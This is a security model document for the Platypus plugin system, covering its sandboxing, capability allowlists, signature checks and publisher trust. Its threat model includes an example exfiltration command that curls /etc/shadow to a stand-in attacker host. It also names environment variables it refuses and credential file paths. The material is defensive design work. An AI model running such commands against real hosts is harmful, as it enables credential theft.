# Plugin security model

Mental model + concrete enforcement points for every layer of the
Platypus plugin system. Read [AUTHORS.md](AUTHORS.md) and
[USERS.md](USERS.md) first for the development + operator
perspectives; this document is the security-architect view.

## Threat model

The system is designed against three classes of adversary:

1. **Malicious plugin author.** They publish a plugin claiming
   benign capabilities ("just monitors disk!") that secretly tries to
   `exec /bin/curl http://evil.example/$(cat /etc/shadow)`. Defended
   by capability declaration + operator-confirmed grant + WebAssembly
   sandbox (no syscalls).

2. **Tampering in transit / at rest.** The .wasm or `plugin.yaml` gets modified
   between the author's signing machine and the agent's wasm
   runtime — by a compromised mirror, a man-in-the-middle on the
   marketplace fetch, or local tampering on the agent host. Defended
   by minisign Ed25519 detached signatures, verified at install **and
   on every load** (cold-start of an extism instance).

3. **Lateral movement after compromise.** An adversary who
   compromised one plugin tries to use that foothold to attack the
   host, the agent's own state, or another plugin's state. Defended
   by linear-memory isolation (each plugin gets its own wazero
   runtime), per-plugin state directories with mode 0700, and
   per-plugin capability allowlists (one breached plugin doesn't
   widen another's surface).

What the system does **not** defend against:

- A compromised agent host (root on the box bypasses all
  user-space sandboxing).
- A compromised system signing key (forged "system" plugins would be
  auto-installed by every agent that trusts the key — rotate via
  agent rebuild).
- Side-channel timing leaks across plugins sharing a CPU.

## Sandbox: WebAssembly + wazero

Every plugin instance is a fresh wazero runtime with:

- **Linear memory only.** No syscalls, no FFI to the agent's Go code
  except through the host functions we explicitly register.
- **Per-call deadline** via `context.WithTimeout` derived from
  `manifest.resources.max_invocation_ms`. wazero's
  `WithCloseOnContextDone(true)` guarantees the runtime actually
  stops when the deadline fires (not just the goroutine that called
  it). A stream lasts as long as its peer; for it the deadline counts the
  time since it last moved data, without the time it waits to do so.
- **Memory cap** via `wazero.RuntimeConfig.WithMemoryLimitPages` set
  from `manifest.resources.max_memory_mb`. A plugin asking for more
  than 1 GiB is rejected at manifest-validation time. The cap applies
  to each wasm instance; the agent keeps at most 4 instances per plugin,
  or 16 for one with streams (`resources.max_instances` lowers or, up to
  16, raises that), and never more than fit in 512 MiB at the plugin's `max_memory_mb`, so
  one plugin's linear memory stays below max(`max_memory_mb`, 512 MiB).
  An instance whose call traps, times out or fails is discarded, and a
  plugin nobody used for 5 minutes is unloaded.
- **No ambient WASI mounts.** EnableWasi=true gives plugins extism's
  WASI stdlib (printf, malloc), but `AllowedPaths` /
  `AllowedHosts` are deliberately empty — every IO must flow through
  one of our host functions.

## Capability model

Capabilities are a small, fixed set defined in
`internal/pluginbundle/manifest.go`:

```
log         kv          sysinfo     exec        commands    fs.read
fs.write    net.http    process     net.dial    net.listen
```

`fs.write`, `process`, `net.dial` and `net.listen` let a plugin change
files, run commands connected to a terminal, open connections and accept
them. `net.http` can be declared and granted, but does not work yet:
every request is refused.

Plugins **cannot invent new capabilities**. Adding a new one means
shipping a new agent build with the matching host function +
enforcement code.

Capability lifecycle:

1. **Declared.** The manifest lists each capability the plugin needs,
   with per-cap parameters (`exec.commands`, `fs.read.paths`,
   `fs.write.paths`, `process.commands`, `net.dial.targets`,
   `net.listen.binds`, `net.http.hosts`).
2. **Granted.** At install time the operator confirms a subset (via
   the web UI dialog or the REST endpoint's
   `granted_capabilities`). The granted set is the **enforced** set;
   the manifest's request is just an upper bound.
3. **Enforced.** Every host function checks the granted set on every
   call. Calls outside the set return `capability_denied`. Calls
   inside the set still respect the per-cap parameters (you can
   read `/etc/nginx` if the path allowlist mentions it; you can't
   read `/etc/shadow` even with `fs.read` granted, unless the
   manifest's `fs.read.paths` lists it AND the operator confirmed).

Defense in depth, three layers:

```
operator confirmation ⊂ manifest declaration ⊂ allCapabilities
```

A plugin update that widens its declaration above what the operator
previously granted triggers a fresh confirmation dialog (the existing
grant is preserved, the new capabilities are presented as an opt-in).

## Path allowlist semantics (`fs.read`)

`capabilities.fs.read.paths` is a list of absolute paths. A read of
path P is allowed iff:

- After `filepath.Clean(P)` and **eager `filepath.EvalSymlinks`**,
  the resolved path equals or descends from one of the allowed
  entries (also resolved through symlinks).
- The check is **component-aware**: `/etc/nginx2` is NOT under
  `/etc/nginx`.
- The plugin can pass either the symlink path or the resolved path —
  same allowlist check applies.
- An entry with `*`, `**` or `?` is a glob matched against the
  resolved path: `*` and `?` stay within one path component, `**`
  crosses them. `/**/.bash_history` allows every file of that name and
  nothing else (the history collector uses one such entry per history
  file name). `/hom?` is the directory `/home` itself, not what is
  below it (the SSH audit collector reads the modes of homes that way,
  and only `/**/.ssh/**` inside them). `/var/log/wtmp.*` allows rotated
  files next to a log without the directory (the login collector).
  `/**/.bashrc` and its like allow the autostart collector the startup
  files of every home, wherever it is, and nothing beside them.
  `/proc/*/comm` gives the containers collector the name of a process, to
  see whether Docker runs, but not its command line or environment.
  The credential file collector has the files it looks for by name
  (`/**/.aws/credentials`), and each directory on the way to one.
  `/proc/*/fd/*` tells the network security collector which process has a
  socket. It does not open what other links there lead to: the resolved path
  is outside the allowlist.

There is no capability for a file's owner and mode alone: `fs.read` allows
`host_fs_stat` and reading. The credential file collector only asks for the
former, which is a promise of its code, checked by its tests, and not
something the agent enforces.

Symlink follow-through is the subtle one. A plugin manifest with
`fs.read.paths: [/etc/nginx]` and an operator-installed
`/etc/nginx/leak -> /etc/shadow` symlink does **NOT** grant access
to /etc/shadow: the resolved path falls outside the allowlist and is
rejected. Tested in `host_fs_test.go`.

On Linux, macOS and BSD a link that belongs neither to root nor to the agent's
user leads only to what its owner has too, or what everybody may read:

- Everybody may read a file with `o+r`, below directories that all have `o+x`.
  A directory needs both to be listed.
- The same holds for a file with more than one name (a hard link) in a directory
  that belongs to such a user, or where others may write.
- Otherwise the error is `capability_denied: link_to_file_of_another_user`. So a
  link to a file that its owner reads only through a group is not followed.
- A plugin with `/` in `fs.read.paths`, such as the file manager's, may read
  everything anyway, so neither this nor the next rule is for it.

A file below a directory of such a user is read only if it is of that user too,
or if everybody may read it: whoever has a directory decides on the names in it.

- This counts at any depth, so also in a directory of root in a home. What is
  below the directories of two users is read only if everybody may.
- A directory where several users can put files is of no user, so what is below it is read only if
  everybody may: one that everybody may write, and one of root that a group may write
  without the sticky bit. In `/tmp` this ends at a directory of root, as nobody else can move it.
  `/var/log` is an exception, because Ubuntu gives it to the group of its log service.
- Otherwise the error is `not read: belongs to another user`. A collector notes
  that and goes on.
- `host_fs_stat` and listing are not affected: owner, mode and size stay known.
- `/proc` and `/sys` are left out, as users give no names there.

The file that is opened, listed or changed is the one that was checked:
the path is walked one directory at a time, and what the walk holds open is
used (`host_fs_at.go`). A path that does not resolve is reported as missing
and not opened; `host_fs_stat` and `host_fs_readlink` still describe
such a link itself. FIFOs, sockets and devices are refused with
`not_regular_file`.

## Command allowlist semantics (`exec`)

`capabilities.exec.commands` (and `capabilities.process.commands`, with
the same rules) lists what a plugin may run. Entries are absolute paths:

- A plain path allows exactly that path, links included: a plugin asking
  to run `/usr/sbin/nginx` gets what the host has there. If the operator
  wants the plugin to run `/usr/local/sbin/nginx` they must add a
  separate entry. There is no prefix or basename matching. Prefer this
  form.
- An entry with `*`, `**` or `?` is a glob (`*` and `?` stay within one
  path component, `**` crosses directories). The requested command must
  be an absolute path without `.`, `..` or doubled separators. Links are
  then followed, the program they lead to must be in the allowlist too,
  and that program is what runs. So `/opt/tool/**` does not cover
  `/opt/tool/sh -> /bin/sh`; list such a command by its own path.
- `*` alone allows every command, bare names looked up in `PATH`
  included. It is meant for the bundled terminal plugin (`sys-process`).

Use a glob only for a directory that only administrators can write to.

Unless `*` is listed, the environment a plugin gives a command must not
change what program or library code runs: variables of the dynamic loader
(`LD_*`, `DYLD_*`, `GCONV_PATH`, `GLIBC_TUNABLES`) and of shell startup
(`BASH_ENV`, `ENV`, exported functions) are refused, and `PATH` may name
the system's own directories only. Grant an interpreter only to a plugin
that you trust to run any code.

A command's timeout also ends the wait for children it leaves behind: five
seconds after it exits or is killed, their output is no longer read.

Arguments are passed through as-is. The agent does not sanitize them: a
plugin allowed to run
`/usr/bin/awk` can run any awk script, which is full code execution.
The reason exec is an opt-in capability is precisely that fact.

The same goes for `/usr/bin/docker`, `podman` and `crictl`, which the
containers collector may run: the plugin only reads, and does not connect
to a stopped Docker, which could start it, but the capability would let it start a privileged container, which is root on the host when
the agent runs as root or is in the `docker` group.

The hardware collector (`sys-hardware-linux`) may run `smartctl`. The plugin
only ever runs `smartctl --json=c -H -A -i -n standby DEVICE`, with a device
from its own list of the host's disks, but **the permission covers the program,
not its arguments**: `smartctl -s off` would switch SMART off in a disk, and
others start a test or change its settings.

The plugin for [web servers](WEB_SERVERS.md) reads
`/etc/nginx` and `/etc/caddy`, which can hold passwords. It returns names, addresses and paths from
them. It and the one for [databases](DATABASES.md) have no `exec`: they ask for fixed commands.

## Fixed commands (`commands`)

`capabilities.commands` lists whole command lines, with the user and a time limit. The plugin says a name; it can
change or add nothing. Before an installation each is shown as one line, and an upgrade that changes one
needs a new approval. It does not include `exec`. Linux agents only ([design](../design/fixed-commands.md)).

- The program, and each directory and link on the way, must belong to root and be writable by nobody else. The agent
  starts the file it checked. Set-user-id programs are refused; for a script its interpreter is checked too.
- The command has no terminal, no input, and only `PATH`, `LC_ALL=C` and `HOME=/dev/null` in its environment.
- To run it as another user, the agent must run as root.

Read the lines all the same: `sh -c` with a harmful script is a fixed command too, and the plugin sees all the output.

The login collector (`sys-logins-linux`, a mandatory system plugin) may
run `/usr/bin/journalctl` and `/bin/journalctl`, which can read the whole
journal of a root agent, not only the entries of sshd, sudo and su that
the plugin asks for. What it returns can hold a password someone typed as
a user name: `user_known: false` marks those, and a consumer of
`collect_auth_events` other than the server has to hide them itself
([names that may be passwords](../inventory/access.md#names-that-may-be-passwords)).

## Signature verification

We use **minisign** Ed25519 (the same algorithm
[minisign(1)](https://jedisct1.github.io/minisign/) writes). One
publisher key per author; .minisig files are detached signatures
sitting next to the .wasm.

One signature covers **the wasm and `plugin.yaml`**. It is made over the
wasm; the trusted comment, which minisign signs with it, has the sha256
of `plugin.yaml` ([the design](../design/signed-manifest.md), #568):

```
trusted comment: platypus-plugin:1 com.example.disk@1.2.0 manifest-sha256:<64 hex digits>
```

So the id, the version and the permissions are the publisher's: any
change to `plugin.yaml`, also of one space, needs a new signature. The
CLI, the server, the agent and the check of the website use the same
function for this, `VerifyPackage` in `internal/pluginbundle/package.go`.

Verification happens three times in the lifecycle:

1. **On the server**, before anything is sent to an agent. System plugins
   are checked once at start; one that fails is left out and logged.
2. **At install** on the agent, before any extract or load. Defends
   against the server / wire / inline upload tampering with bytes between
   the operator's session and disk.
3. **At every load**, including agent reboot. Defends against post-
   install tampering on the host's filesystem.

Failure at install → agent emits `signature_mismatch` or
`manifest_changed`, leaves nothing behind on disk. Failure at re-load →
the plugin is not loaded and the agent logs why; its files stay where
they are.

**The signature has to cover `plugin.yaml`.** The CLI, the server and the
agent refuse a plugin whose signature covers the wasm only
(`manifest_not_signed`); its author has to sign it again. An agent from
v2.8.0 on does not run one that was installed long ago either: its log says so at
start (`plugin.load.failed`), and the plugin is no longer in the list of the host.

## Publisher key pinning

An install request carries the publisher's public key next to the
signed wasm, so a signature on its own only proves the plugin is what
the server vouches for. The agent pins keys by key id:

- **System publisher key.** Compiled into the agent
  (`SystemPublisherKey` in `internal/pluginbundle/system_publisher.go`,
  the same key as the server's
  `internal/server/sysplugins/embedded/system-plugins/publisher.pub`;
  a test keeps them equal). An install presenting another key under
  its key id is refused, and at load time that key id always resolves
  to the compiled-in key, whatever `publishers/` holds.
- **Every other key id: trust on first use.** The first key that
  installs a plugin under a key id is stored in
  `publishers/<key_id>.pub`. A later install presenting a different
  key for the same id is refused with `publisher_key_conflict` (logged
  on the agent, reported to the server as the install's failure) and
  the stored key is never overwritten, so installed plugins keep
  resolving the key they were verified with.

Pinning does not stop a server from introducing a key id the agent has
never seen: which keys may sign what the server installs is the
server's decision (below).

## The plugin index

An index carries publisher keys, so whoever can change it can make a server
trust a key. The official one is therefore signed, with the system key
([design](../design/plugin-directory.md)). A server takes it only when

- the signature `index.json.minisig` is over the whole file and says
  `platypus-index:1`, so the signature of a plugin does not do;
- it was made no earlier than the last one that this server accepted from the
  address.

It then compares both the wasm and `plugin.yaml` of a plugin with the sha256 in
the index before it installs them.

An index of your own may be unsigned, unless one from the same address was
signed before. Then whoever can change the file can introduce keys.

## Server publisher trust

The server keeps one global list of plugin publisher keys
(`plugin_publishers`, managed with `admin:settings`; #475) and vets
the key of every install it sends (one agent, many agents, the
marketplace, files or the system bundle) before any agent sees it:

1. The manifest's `signature.key_id` must name the key sent with it
   (either spelling, see `KeyIDMatches`); otherwise the install is a
   400.
2. An id under `com.platypus.` is reserved for the plugins that come with
   Platypus. It needs the system publisher key, or the key of the
   server's own [override](#system-plugin-trust); any other key is a 400,
   trusted or not. An index entry like it is ignored.
3. A key whose id the server already knows with another key (or that
   claims the system key's id) is refused with 409
   `publisher_key_conflict`, so a conflict no longer has to reach an
   agent to be caught.
4. A key seen for the first time is recorded, untrusted, with who sent
   it (`first_seen_by`, `user:<id>`). Keys of plugins agents already
   run are recorded the same way, by id only (`agent:<id>`), when the
   server lists or reconciles an agent's plugins. Recording never
   trusts a key and never stops those plugins.
5. The key must be trusted, unless the setting
   `plugins.allow_unknown_publishers` is on; otherwise the install is
   refused with 409 `publisher_not_trusted` (body: `error`, `code`,
   `plugin_id`, `version`, `key_id`). A bulk install is refused once,
   as a whole: no agent gets the build.

A key is trusted when it is:

- **the system publisher key** compiled into the server (implicit,
  never stored; installs signed with it skip the check),
- **listed by the marketplace index** for the plugin version being
  installed (implicit, not stored: the index URL is the admin's
  choice), unless an
  admin withdrew the trust in the key. Only the configured index counts:
  without one, or with another, the server forgets what the previous one
  listed,
- or **trusted by an admin** (`PUT /api/v1/plugins/publishers/:key_id`,
  audit action `plugin.publisher.trust`; `DELETE` withdraws it,
  `plugin.publisher.untrust`).

Every install's activity row records `publisher_key_id` and
`publisher_status` (`system`, `trusted`, `marketplace` or `unknown`).
The web UI shows the same status as a badge next to every plugin and
in the install dialogs, so an operator sees an unknown publisher
before installing; MCP clients can read it (`list_plugins`) but cannot
change trust.

**Default.** A fresh deployment refuses unknown publishers
(`plugins.allow_unknown_publishers` is false). A deployment that
already had projects or hosts when the migration that added the list
ran (000068) gets the setting seeded true, so installs that worked
before keep working; an admin turns it off once the keys in use are
trusted. Resetting the setting returns it to the default, false.

**What a trusted key means.** The trust decision is about who made the
plugin, not about what its `plugin.yaml` asks for: capabilities are still
confirmed by the operator at install. The agent's own pinning (above) still trusts
a new key id on first use; the server's list is what keeps unknown
keys from reaching it.

## Scope changes on upgrade

An operator confirmed the capabilities of the version they installed, not
of later ones. So the server compares every install over an installed plugin (an
upgrade, a rollback, or an install of the same id by any route) with
what the agent runs now, from a live list (#475):

- An upgrade keeps the host's grants that the new version still
  requests; families it newly requests stay ungranted unless the
  request grants them.
- The change **widens** when a family is granted for the first time,
  a granted family reaches new paths, commands or hosts, the build is
  signed by another key than the installed plugin, or the agent does
  not report the installed plugin's declared scope (agents built before
  #475; the change is then unknown and treated as widening).
- A widening change is refused with 409 `scope_change_needs_approval` (carrying the change)
  until the request sets `confirm_scope_change`. The approval can be
  bound to the change that was reviewed: `scope_digest`, a hash of the
  versions, keys, granted families and added entries, must then match
  the change computed at install time. Bulk upgrades and installs
  require the digest, so an approval reviewed for one host cannot
  widen a host whose change differs; those hosts report
  `needs_approval` and get nothing.
- The publisher check above runs first, for every upgrade.
- **The system plugins that every host has are exempt**: reconcile upgrades
  them without approval (the operator trusts them by trusting the build). When a
  reconcile upgrade widens a system plugin's scope, the server logs a
  warning and records an activity row `plugin.system.scope_widened`
  (actor `system:reconcile`) with the change.
- [Those that somebody chose](USERS.md#included-with-the-server) for a host are not
  exempt. Reconcile upgrades one only if the new version declares nothing more, with the
  capabilities it was given. An agent older than v2.0.0 does not say what the installed one
  declares; it gets the new version with the capabilities it was given. Everything else waits for an approval, as above.

The web UI never sends `confirm_scope_change` on its own: its upgrade,
install and bulk dialogs show the change from the server and send the
approval, with that change's digest, only after the operator ticks a
box under it. A bulk dialog asks once per digest, for the hosts that
share it. MCP has no install or upgrade tool.

Activity rows of installs over an installed plugin carry
`from_version`, `scope_widens`, `scope_digest` and, for a widening
change, `scope_approval` (`confirmed`, `system`, or `missing` on a
refused one).

## System plugin trust

System plugins (the bundles under
`internal/server/sysplugins/embedded/system-plugins/`) are signed by a
single **system signing key**. Its public half ships in the server
binary (`publisher.pub`, sent with every system plugin install) and in
the agent binary (see pinning above). The matching secret lives outside
the repo; only Platypus maintainers can produce new system-plugin
bundles.

System plugins:

- Are pushed by the server on every agent connect (reconcile), also in
  place of a build under the same id that another key signed.
- Are granted **every capability they declare** (no operator
  prompt — the operator implicitly trusts them by trusting the
  agent build).
- Refuse to uninstall via REST (`ErrPluginIsSystem`); the reconcile
  would reinstall them on the next connect anyway.

An operator can override the bundles with a tree under
`<data-dir>/system-plugins/` (its `publisher.pub` selects it). An
override signed with the built-in key is used as is. One with any other
publisher key makes the server refuse to start unless it runs with
`--system-plugins-custom-key` (`PLATYPUS_SYSTEM_PLUGINS_CUSTOM_KEY`), so
a key dropped onto the data volume cannot silently become the trust
anchor. Reconcile pushes the override's plugins as before, but a manual
install from it (`install_system`) goes through the server's publisher
check like any other key: a server admin trusts the custom key, or the
install is refused. A custom key must use its own key id; agents refuse it under
the built-in key's id.

An agent now accepts a reserved id (`com.platypus.*`) only when its bundle is
signed by that agent's own built-in system key, so a custom-key override's
system plugins are refused by a stock agent with `reserved_id_untrusted_signer`;
they install and run only on agents rebuilt with the custom key as their
built-in system key. Agents up to v2.11.0 accepted them, so a
deployment that relies on custom-key system plugins must now ship a matching
agent build alongside the server.

Rotation: bumping the system signing key is a coordinated event —
`task plugins:stage -- --new-key` makes the new key (without the flag it
stops when the key is not there), the new key replaces `publisher.pub` and `SystemPublisherKey`, every
system plugin is re-signed with the new key, and server and agents are
rebuilt + redeployed. Agents of v2.11.0 and older trust the new
key on first use under its new key id. Newer ones refuse the new system plugins
until they are upgraded.

## Resource accounting

Every Invoke records into the agent's structured log:

- `plugin_id`, `method`, `correlation_id`
- `granted_capabilities` (the set the call actually ran under)
- `elapsed_ms`
- `error` (empty on success, `capability_denied: …` etc. otherwise)

The server's activity log mirrors install / uninstall / enable
events. Together these give a complete forensic record: which
operator installed which plugin signed by which key, what the plugin
was granted to do, every time it was called, and how long each call
took.

## What an attacker has to do

To get a malicious plugin running on an agent, an attacker must
either:

1. **Compromise a publisher key** the agent already trusts. Deploy
   a forged plugin signed by that key. Mitigation: rotate the
   publisher key (operator removes the old `.pub` from
   `publishers/`, distributes a new one). The forged plugin keeps
   running until next reboot; revocation is a Phase 2 feature.

2. **Compromise the agent host** with root. Bypass everything. The
   plugin sandbox doesn't matter at this point.

3. **Persuade an operator to install + grant `exec` + add the right
   command to the allowlist**. This is plain social engineering and
   not something the technical sandbox addresses; the goal is to
   make capability grants prominently visible in the install dialog
   so an operator notices an unjustified `exec` request.

The system does NOT defend against:

- An author publishing a malicious plugin without elevated
  capabilities. The plugin runs in a 32 MB sandbox with no IO; worst
  case it returns wrong data on the methods it exports. Detection is
  reputational, not technical.

## Auditing checklist

Before granting a third-party plugin capabilities on a production
agent:

- [ ] Verified the publisher key out-of-band (source: who? signing
      ceremony: when?).
- [ ] Read the manifest's `capabilities` block. Could the requested
      grants do harm if the plugin were malicious?
- [ ] Read the manifest's `homepage` + author. Reputable?
- [ ] Confirmed the .wasm sha256 matches whatever the publisher
      announced (if marketplace, the index repo records this).
- [ ] Granted the **minimum** capability subset that lets the plugin
      function. Widen later only on demonstrated need.
- [ ] Set up alerting on `plugin.invoke` log lines with non-empty
      `error` field — a plugin that's being told `capability_denied`
      a lot is either misconfigured or trying to do things it
      shouldn't.

## See also

- [AUTHORS.md](AUTHORS.md) — building plugins
- [USERS.md](USERS.md) — installing + managing plugins
- `internal/agent/plugin/host_*.go` — the actual enforcement code
